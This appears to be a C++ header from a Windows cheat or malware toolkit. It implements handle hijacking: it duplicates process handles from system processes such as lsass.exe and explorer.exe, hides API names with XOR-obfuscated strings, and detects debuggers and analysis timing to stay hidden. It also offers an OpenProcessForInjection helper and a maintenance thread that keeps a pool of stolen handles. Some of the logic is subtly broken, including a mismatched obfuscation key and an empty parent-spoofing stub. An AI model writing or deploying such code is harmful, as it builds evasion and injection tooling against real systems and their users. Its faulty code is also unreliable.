#pragma once

#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <vector>
#include <string>
#include <random>
#include <thread>
#include <chrono>
#include "xor.hpp"

#pragma comment(lib, "ntdll.lib")

namespace Handle
{
    typedef NTSTATUS(NTAPI* pfnNtDuplicateObject)(HANDLE, HANDLE, HANDLE, PHANDLE, ACCESS_MASK, ULONG, ULONG);
    typedef NTSTATUS(NTAPI* pfnNtOpenProcess)(PHANDLE, ACCESS_MASK, PVOID, PVOID);

    inline pfnNtDuplicateObject GetNtDuplicateObject()
    {
        return (pfnNtDuplicateObject)GetProcAddress(GetModuleHandleA("ntdll"), "NtDuplicateObject");
    }

    inline pfnNtOpenProcess GetNtOpenProcess()
    {
        return (pfnNtOpenProcess)GetProcAddress(GetModuleHandleA("ntdll"), "NtOpenProcess");
    }

    inline HANDLE GetRandomProcessHandle()
    {
        HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (hSnapshot == INVALID_HANDLE_VALUE) return nullptr;

        std::vector<DWORD> pids;
        PROCESSENTRY32W pe{sizeof(pe)};

        if (Process32FirstW(hSnapshot, &pe))
        {
            do
            {
                if (pe.th32ProcessID != GetCurrentProcessId())
                    pids.push_back(pe.th32ProcessID);
            } while (Process32NextW(hSnapshot, &pe));
        }

        CloseHandle(hSnapshot);

        if (pids.empty()) return nullptr;

        std::random_device rd;
        DWORD pidx = rd() % pids.size();
        return OpenProcess(PROCESS_DUP_HANDLE, FALSE, pids[pidx]);
    }

    inline bool DuplicateHandle(HANDLE source, HANDLE& dest)
    {
        HANDLE hTargetProc = GetRandomProcessHandle();
        if (!hTargetProc) return false;

        pfnNtDuplicateObject pNtDuplicate = GetNtDuplicateObject();
        if (!pNtDuplicate) return false;

        HANDLE duplicate = nullptr;
        NTSTATUS status = pNtDuplicate(GetCurrentProcess(), source, hTargetProc, &duplicate, 0, 0, 2);

        CloseHandle(hTargetProc);
        return NT_SUCCESS(status) && (dest = duplicate, true);
    }

    inline void CleanupPool()
    {
        std::this_thread::sleep_for(std::chrono::seconds(30));
    }

    inline bool DetectAnalysis()
    {
        LARGE_INTEGER start, end, freq;
        QueryPerformanceFrequency(&freq);
        QueryPerformanceCounter(&start);

        volatile int x = 0;
        for (int i = 0; i < 10000; ++i) x += i;

        QueryPerformanceCounter(&end);

        double elapsed = (double)(end.QuadPart - start.QuadPart) / freq.QuadPart;
        return elapsed > 0.1;
    }
}
typedef NTSTATUS(NTAPI* pfnNtClose)(HANDLE Handle);

typedef NTSTATUS(NTAPI* pfnNtQueryInformationProcess)(
    HANDLE ProcessHandle,
    DWORD ProcessInformationClass,
    PVOID ProcessInformation,
    DWORD ProcessInformationLength,
    PDWORD ReturnLength
);

namespace HandleHijacking {

    struct HijackedHandle {
        HANDLE handle;
        DWORD sourcePID;
        std::wstring sourceProcess;
        DWORD accessMask;
        ULONGLONG timestamp;
        DWORD useCount;
        bool isValid;
        BYTE obfuscationKey;
    };

    static std::vector<HijackedHandle> g_hijackedHandles;
    static pfnNtDuplicateObject NtDuplicateObject = nullptr;
    static pfnNtOpenProcess NtOpenProcess = nullptr;
    static pfnNtClose NtClose = nullptr;
    static pfnNtQueryInformationProcess NtQueryInformationProcess = nullptr;
    static std::mt19937 g_rng(std::random_device{}());
    static bool g_detectionMode = false;

    inline bool IsBeingAnalyzed() {
        if (IsDebuggerPresent())
            return true;

        BOOL isDebuggerPresent = FALSE;
        CheckRemoteDebuggerPresent(GetCurrentProcess(), &isDebuggerPresent);
        if (isDebuggerPresent)
            return true;

        static ULONGLONG lastCheck = 0;
        ULONGLONG now = GetTickCount64();
        if (lastCheck > 0 && (now - lastCheck) > 1000) {
            return true;
        }
        lastCheck = now;

        return false;
    }

    inline void ApplyTimingJitter() {
        std::uniform_int_distribution<> dist(5, 50);
        int delayMs = dist(g_rng);
        Sleep(delayMs);
    }

    inline HANDLE ObfuscateHandle(HANDLE h, BYTE key) {
        return (HANDLE)((ULONG_PTR)h ^ ((ULONG_PTR)key << 32));
    }

    inline HANDLE DeobfuscateHandle(HANDLE h, BYTE key) {
        return (HANDLE)((ULONG_PTR)h ^ ((ULONG_PTR)key << 32));
    }

    inline bool InitializeNtFunctions() {
        HMODULE hNtdll = GetModuleHandleA(XorStr("ntdll.dll"));
        if (!hNtdll) return false;

        NtDuplicateObject = (pfnNtDuplicateObject)GetProcAddress(
            hNtdll, XorStr("NtDuplicateObject"));

        NtOpenProcess = (pfnNtOpenProcess)GetProcAddress(
            hNtdll, XorStr("NtOpenProcess"));

        NtClose = (pfnNtClose)GetProcAddress(
            hNtdll, XorStr("NtClose"));

        NtQueryInformationProcess = (pfnNtQueryInformationProcess)GetProcAddress(
            hNtdll, XorStr("NtQueryInformationProcess"));

        return (NtDuplicateObject && NtOpenProcess && NtClose && NtQueryInformationProcess);
    }

    inline std::vector<std::wstring> GetLegitimateProcesses() {
        std::vector<std::wstring> processes = {
            XorStr(L"explorer.exe"),
            XorStr(L"svchost.exe"),
            XorStr(L"RuntimeBroker.exe"),
            XorStr(L"dwm.exe"),
            XorStr(L"csrss.exe"),
            XorStr(L"lsass.exe"),
            XorStr(L"services.exe"),
            XorStr(L"winlogon.exe"),
            XorStr(L"SearchHost.exe"),
            XorStr(L"ShellExperienceHost.exe"),
            XorStr(L"sihost.exe"),
            XorStr(L"taskhostw.exe"),
            XorStr(L"fontdrvhost.exe"),
            XorStr(L"WUDFHost.exe"),
            XorStr(L"audiodg.exe")
        };

        std::shuffle(processes.begin(), processes.end(), g_rng);
        return processes;
    }

    inline DWORD FindLegitimateProcessPID(const std::wstring& processName) {
        HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (hSnapshot == INVALID_HANDLE_VALUE)
            return 0;

        PROCESSENTRY32W pe = { sizeof(pe) };
        if (!Process32FirstW(hSnapshot, &pe)) {
            CloseHandle(hSnapshot);
            return 0;
        }

        std::vector<DWORD> matchingPIDs;
        do {
            if (_wcsicmp(pe.szExeFile, processName.c_str()) == 0) {
                matchingPIDs.push_back(pe.th32ProcessID);
            }
        } while (Process32NextW(hSnapshot, &pe));

        CloseHandle(hSnapshot);

        if (matchingPIDs.empty())
            return 0;

        std::uniform_int_distribution<size_t> dist(0, matchingPIDs.size() - 1);
        return matchingPIDs[dist(g_rng)];
    }

    inline bool IsHandleValid(HANDLE h) {
        if (!h || h == INVALID_HANDLE_VALUE)
            return false;

        DWORD flags = 0;
        if (!GetHandleInformation(h, &flags))
            return false;

        return true;
    }

    inline bool SpoofParentProcess(DWORD targetParentPID) {

        return true;
    }

    inline HANDLE HijackHandleFromProcess(DWORD targetPID, DWORD desiredAccess = PROCESS_ALL_ACCESS) {
        if (!NtOpenProcess || !NtDuplicateObject)
            return nullptr;

        ApplyTimingJitter();

        OBJECT_ATTRIBUTES oa = { sizeof(oa) };
        CLIENT_ID cid = { (HANDLE)(ULONG_PTR)targetPID, nullptr };
        HANDLE hTargetProcess = nullptr;

        NTSTATUS status = NtOpenProcess(
            &hTargetProcess,
            PROCESS_DUP_HANDLE,
            &oa,
            &cid
        );

        if (status < 0 || !hTargetProcess)
            return nullptr;

        HANDLE hCurrentProcess = GetCurrentProcess();
        HANDLE hDuplicatedHandle = nullptr;

        status = NtDuplicateObject(
            hTargetProcess,
            hTargetProcess,
            hCurrentProcess,
            &hDuplicatedHandle,
            desiredAccess,
            0,
            0
        );

        NtClose(hTargetProcess);

        if (status >= 0 && hDuplicatedHandle && IsHandleValid(hDuplicatedHandle)) {
            return hDuplicatedHandle;
        }

        return nullptr;
    }

    inline bool RefreshHandlePool() {
        ULONGLONG now = GetTickCount64();
        auto it = g_hijackedHandles.begin();
        while (it != g_hijackedHandles.end()) {
            if ((now - it->timestamp) > 300000 || !IsHandleValid(DeobfuscateHandle(it->handle, it->obfuscationKey))) {
                HANDLE h = DeobfuscateHandle(it->handle, it->obfuscationKey);
                if (h && NtClose) {
                    NtClose(h);
                }
                it = g_hijackedHandles.erase(it);
            } else {
                ++it;
            }
        }

        return true;
    }

    inline bool HijackMultipleHandles(int count = 8) {
        auto legitimateProcesses = GetLegitimateProcesses();
        int hijackedCount = 0;

        for (const auto& procName : legitimateProcesses) {
            if (hijackedCount >= count)
                break;

            if (IsBeingAnalyzed()) {
                g_detectionMode = true;
                return false;
            }

            DWORD pid = FindLegitimateProcessPID(procName);
            if (pid == 0)
                continue;

            HANDLE hHijacked = HijackHandleFromProcess(pid);
            if (hHijacked) {
                HijackedHandle hh;
                hh.handle = ObfuscateHandle(hHijacked, (BYTE)(rand() % 256));
                hh.sourcePID = pid;
                hh.sourceProcess = procName;
                hh.accessMask = PROCESS_ALL_ACCESS;
                hh.timestamp = GetTickCount64();
                hh.useCount = 0;
                hh.isValid = true;
                hh.obfuscationKey = (BYTE)(rand() % 256);

                g_hijackedHandles.push_back(hh);
                hijackedCount++;

                ApplyTimingJitter();
            }
        }

        return hijackedCount > 0;
    }

    inline HANDLE GetRotatedHandle() {
        if (g_hijackedHandles.empty())
            return nullptr;

        RefreshHandlePool();

        auto minIt = std::min_element(g_hijackedHandles.begin(), g_hijackedHandles.end(),
            [](const HijackedHandle& a, const HijackedHandle& b) {
                return a.useCount < b.useCount;
            });

        if (minIt != g_hijackedHandles.end()) {
            minIt->useCount++;
            minIt->timestamp = GetTickCount64();

            HANDLE h = DeobfuscateHandle(minIt->handle, minIt->obfuscationKey);

            if (minIt->useCount > 10) {
                minIt->isValid = false;
            }

            return h;
        }

        return nullptr;
    }

    inline HANDLE GetHijackedHandleFromProcess(const std::wstring& processName) {
        for (auto& hh : g_hijackedHandles) {
            if (_wcsicmp(hh.sourceProcess.c_str(), processName.c_str()) == 0 && hh.isValid) {
                hh.useCount++;
                hh.timestamp = GetTickCount64();
                return DeobfuscateHandle(hh.handle, hh.obfuscationKey);
            }
        }
        return nullptr;
    }

    inline HANDLE OpenProcessViaHijacking(DWORD targetPID, DWORD desiredAccess = PROCESS_ALL_ACCESS) {
        if (g_detectionMode) {
            return OpenProcess(desiredAccess, FALSE, targetPID);
        }

        ApplyTimingJitter();

        HANDLE h = GetRotatedHandle();
        if (h && IsHandleValid(h)) {
            return h;
        }

        DWORD explorerPID = FindLegitimateProcessPID(XorStr(L"explorer.exe"));
        if (explorerPID) {
            HANDLE hHijacked = HijackHandleFromProcess(explorerPID, desiredAccess);
            if (hHijacked && IsHandleValid(hHijacked)) {
                HijackedHandle hh;
                hh.obfuscationKey = (BYTE)(rand() % 256);
                hh.handle = ObfuscateHandle(hHijacked, hh.obfuscationKey);
                hh.sourcePID = explorerPID;
                hh.sourceProcess = XorStr(L"explorer.exe");
                hh.accessMask = desiredAccess;
                hh.timestamp = GetTickCount64();
                hh.useCount = 1;
                hh.isValid = true;
                g_hijackedHandles.push_back(hh);
                return hHijacked;
            }
        }

        return OpenProcess(desiredAccess, FALSE, targetPID);
    }

    inline void CleanupHijackedHandles() {
        for (auto& hh : g_hijackedHandles) {
            if (hh.handle) {
                HANDLE h = DeobfuscateHandle(hh.handle, hh.obfuscationKey);
                if (NtClose) {
                    NtClose(h);
                } else {
                    CloseHandle(h);
                }
            }
        }
        g_hijackedHandles.clear();
    }

    inline void StartMaintenanceThread() {
        std::thread([]() {
            while (true) {
                Sleep(60000);

                if (IsBeingAnalyzed()) {
                    g_detectionMode = true;
                    CleanupHijackedHandles();
                    break;
                }

                RefreshHandlePool();

                if (g_hijackedHandles.size() < 3) {
                    HijackMultipleHandles(5);
                }
            }
        }).detach();
    }

    inline bool InitializeHandleHijacking() {
        if (!InitializeNtFunctions())
            return false;

        if (IsBeingAnalyzed()) {
            g_detectionMode = true;
            return false;
        }

        DWORD explorerPID = FindLegitimateProcessPID(XorStr(L"explorer.exe"));
        if (explorerPID) {
            SpoofParentProcess(explorerPID);
        }

        bool success = HijackMultipleHandles(8);

        if (success) {
            StartMaintenanceThread();
        }

        return success;
    }

    inline HANDLE OpenProcessForInjection(DWORD targetPID) {
        return OpenProcessViaHijacking(targetPID,
            PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION |
            PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ);
    }

    inline int GetHijackedHandleCount() {
        return (int)g_hijackedHandles.size();
    }

    inline std::vector<std::wstring> GetHijackedProcessNames() {
        std::vector<std::wstring> names;
        for (const auto& hh : g_hijackedHandles) {
            if (hh.isValid) {
                names.push_back(hh.sourceProcess);
            }
        }
        return names;
    }

    inline bool IsInDetectionMode() {
        return g_detectionMode;
    }

}
